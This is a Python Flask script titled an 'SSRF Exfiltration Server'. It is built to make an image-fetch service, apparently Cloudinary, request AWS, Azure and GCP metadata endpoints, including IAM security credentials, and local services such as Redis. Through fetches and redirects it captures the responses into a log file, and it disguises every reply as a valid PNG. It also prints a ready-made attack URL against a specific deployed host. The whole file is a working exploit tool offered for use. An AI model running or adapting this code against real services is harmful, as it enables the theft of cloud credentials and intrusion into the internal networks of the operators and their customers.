import base64
import logging
from datetime import datetime

import requests

from flask import Flask, Response, request

app = Flask(__name__)

# Configure logging
logging.basicConfig(
    filename="ssrf_logs.txt", level=logging.INFO, format="%(asctime)s - %(message)s"
)

# 1x1 transparent PNG (valid image)
PIXEL_PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
)

# List of targets to test
TARGETS = {
    "aws-meta": "http://169.254.169.254/latest/meta-data/",
    "aws-hostname": "http://169.254.169.254/latest/meta-data/hostname",
    "aws-iam": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "aws-identity": "http://169.254.169.254/latest/dynamic/instance-identity/document",
    "azure-meta": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "gcp-meta": "http://metadata.google.internal/computeMetadata/v1/",
    "localhost": "http://127.0.0.1/",
    "localhost-redis": "http://127.0.0.1:6379/",
}


@app.route("/")
def index():
    """Landing page showing available endpoints"""
    html = "<h1>SSRF Exfiltration Server</h1><h2>Available Endpoints:</h2><ul>"
    for name, url in TARGETS.items():
        html += f'<li><a href="/fetch/{name}">/fetch/{name}</a> → {url}</li>'
    html += "</ul><h2>Custom Target:</h2>"
    html += '<form action="/fetch/custom" method="GET">'
    html += '<input name="url" placeholder="http://target.com" size="50">'
    html += '<input type="submit" value="Fetch"></form>'
    html += '<h2>Logs:</h2><a href="/logs">View Logs</a>'
    return html


@app.route("/fetch/<target>")
def fetch_target(target):
    """Fetch metadata from target and return valid image"""

    # Get target URL
    if target == "custom":
        target_url = request.args.get("url", "")
        if not target_url:
            return "Error: No URL provided", 400
    else:
        target_url = TARGETS.get(target)
        if not target_url:
            return "Error: Unknown target", 404

    log_entry = f"\n{'='*80}\n"
    log_entry += f"Target: {target}\n"
    log_entry += f"URL: {target_url}\n"
    log_entry += f"Cloudinary IP: {request.remote_addr}\n"
    log_entry += f"User-Agent: {request.headers.get('User-Agent')}\n"
    log_entry += f"{'='*80}\n"

    # Try to fetch the target
    try:
        # Set headers for cloud metadata services
        headers = {
            "Metadata-Flavor": "Google",  # For GCP
            "Metadata": "true",  # For Azure
        }

        # Fetch with timeout
        response = requests.get(
            target_url, headers=headers, timeout=5, allow_redirects=True
        )

        log_entry += f"Status: {response.status_code}\n"
        log_entry += f"Response Headers:\n"
        for key, value in response.headers.items():
            log_entry += f"  {key}: {value}\n"

        log_entry += f"\nResponse Body ({len(response.content)} bytes):\n"
        log_entry += "-" * 80 + "\n"

        # Try to decode as text
        try:
            log_entry += response.text[:5000]  # First 5000 chars
            if len(response.text) > 5000:
                log_entry += f"\n... (truncated, total {len(response.text)} chars)"
        except:
            log_entry += f"[Binary data: {len(response.content)} bytes]\n"
            log_entry += response.content[:500].hex()

        log_entry += "\n" + "=" * 80 + "\n"

        # Log to file
        logging.info(log_entry)

        # Also print to console
        print(log_entry)

        # Return success message in custom header + valid image
        return Response(
            PIXEL_PNG,
            mimetype="image/png",
            headers={
                "X-SSRF-Success": "true",
                "X-SSRF-Status": str(response.status_code),
                "X-SSRF-Length": str(len(response.content)),
                "Cache-Control": "no-cache",
            },
        )

    except requests.exceptions.Timeout:
        log_entry += "Error: Request timed out\n"
        logging.info(log_entry)
        print(log_entry)

        return Response(
            PIXEL_PNG, mimetype="image/png", headers={"X-SSRF-Error": "Timeout"}
        )

    except Exception as e:
        log_entry += f"Error: {str(e)}\n"
        logging.info(log_entry)
        print(log_entry)

        return Response(
            PIXEL_PNG, mimetype="image/png", headers={"X-SSRF-Error": str(e)[:100]}
        )


@app.route("/logs")
def view_logs():
    """View collected logs"""
    try:
        with open("ssrf_logs.txt", "r") as f:
            logs = f.read()
        return f"<pre>{logs}</pre>"
    except FileNotFoundError:
        return "No logs yet"


@app.route("/redirect/<target>")
def redirect_target(target):
    """Alternative: Use HTTP redirect"""
    target_url = TARGETS.get(target, "")
    if not target_url:
        return "Unknown target", 404

    logging.info(f"Redirect requested: {target} → {target_url}")

    from flask import redirect

    return redirect(target_url, code=302)


if __name__ == "__main__":
    print("=" * 80)
    print("SSRF Exfiltration Server Starting...")
    print("=" * 80)
    print("\nAfter deploying, test with Cloudinary:")
    print(
        "https://res.cloudinary.com/dgqfmuazf/image/fetch/https://office-greenlungfish.onpella.app/fetch/aws-meta"
    )
    print("\nMonitor logs in real-time:")
    print("  tail -f ssrf_logs.txt")
    print("=" * 80)

    # Run on all interfaces
    app.run(host="0.0.0.0", port=8080, debug=True)
